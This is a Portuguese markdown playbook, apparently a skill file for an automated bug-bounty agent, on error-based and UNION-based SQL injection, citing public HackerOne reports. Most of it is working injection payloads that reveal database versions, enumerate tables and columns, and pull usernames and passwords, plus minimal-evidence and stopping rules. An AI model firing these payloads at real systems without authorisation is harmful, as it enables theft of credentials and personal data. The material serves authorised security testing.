---
title: SQLi — Error-based e Union-based
tags: [sqli, error-based, union, extractvalue, updatexml, columns, version, in-band]
upstream: hexbrainai.com (HackerOne #1046084 Automattic union, #3395221 Revive error, #531051 Starbucks error, #403616 Zomato sleep+version, #2633959 MTN path)
---

# SQLi — error-based e union-based

> As provas **in-band** mais fortes: o dado do banco volta na própria resposta.
> Error-based força a versão/tabela a aparecer no erro; Union concatena suas
> colunas ao resultado legítimo.

## Quando usar

- A injeção já está confirmada (`sqli-deteccao-e-contexto`) e a resposta é
  visível.
- Você quer **extrair** dados diretamente, não por tempo.

## 1. Error-based (MySQL/MariaDB)

```sql
' AND EXTRACTVALUE(1,CONCAT(0x7e,VERSION()))-- -
' AND UPDATEXML(1,CONCAT(0x7e,(SELECT table_name FROM information_schema.tables LIMIT 1)),1)-- -
' AND (SELECT 1 FROM(SELECT COUNT(*),CONCAT((SELECT VERSION()),FLOOR(RAND(0)*2))x FROM information_schema.tables GROUP BY x)a)-- -
```

Revive #3395221: `EXTRACTVALUE` revelou o nome do banco. A mensagem de erro
**precisa** conter o valor; se o app suprime erros, use blind.

## 2. Union-based: descobrir colunas

```sql
' ORDER BY 1-- -        # aumente até erro -> nº de colunas
' UNION SELECT 1,2,3-- -
' UNION SELECT 1,2,@@VERSION#          # MySQL
' UNION SELECT NULL,NULL,VERSION()-- -
```

Intensivo de DB #1046084: `commenthistory/$id union select 1,2,@@VERSION#` →
`10.1.32-MariaDB` na resposta (refletido). Confirme que as colunas casam em
tipo/número; use `NULL` para evitar erro de tipo.

## 3. Extrair schema e dados

```sql
' UNION SELECT 1,2,GROUP_CONCAT(table_name) FROM information_schema.tables WHERE table_schema=database()-- -
' UNION SELECT 1,2,GROUP_CONCAT(column_name) FROM information_schema.columns WHERE table_name='users'-- -
' UNION SELECT 1,username,password FROM users LIMIT 1-- -
```

Pare após extrair o **mínimo** que prova (versão + 1 tabela/coluna sensível).

## 4. Path-based e numérico

MTN #2633959: `.../customerId/732562'/contactPersonId/0` quebrou a query — o
path virava string. Teste aspas em cada segmento do path.

## 5. Confirmar

| Prova | Como |
|---|---|
| error | versão/tabela no erro |
| union | dado extraído na resposta |
| colunas | `ORDER BY`/`NULL` casando |

## Evidência mínima (`record_finding`)

- `endpoint` + `param` + payload (error ou union).
- `evidence`: trecho literal da resposta com `VERSION()`/tabela/dado.
- `control_evidence`: o mesmo param sem injeção (resposta normal).
- `impact`: o que o dado exposto permite (PII, credenciais).

## Cobertura (`record_coverage`)

- `error` — mensagem revela valor?
- `colunas` — quantas?
- `union` — extração funciona?
- `dado` — versão/tabela/coluna obtidos?

## Falsos positivos e kill signals

- Erro suprimido (página genérica) → não é error-based; use blind.
- Union com nº de colunas errado → erro; ajuste.
- Valor "extraído" é eco do seu payload (reflexão, não query).
- WAF bloqueia `UNION`/`EXTRACTVALUE` → ver `sqli-waf-e-bypass`.

## Orçamento e parada

- `ORDER BY`/`NULL` para colunas; depois 1 extração.
- Não dumpe a base; versão + 1 tabela bastam para provar.
- Redija PII/credenciais reais na evidência.
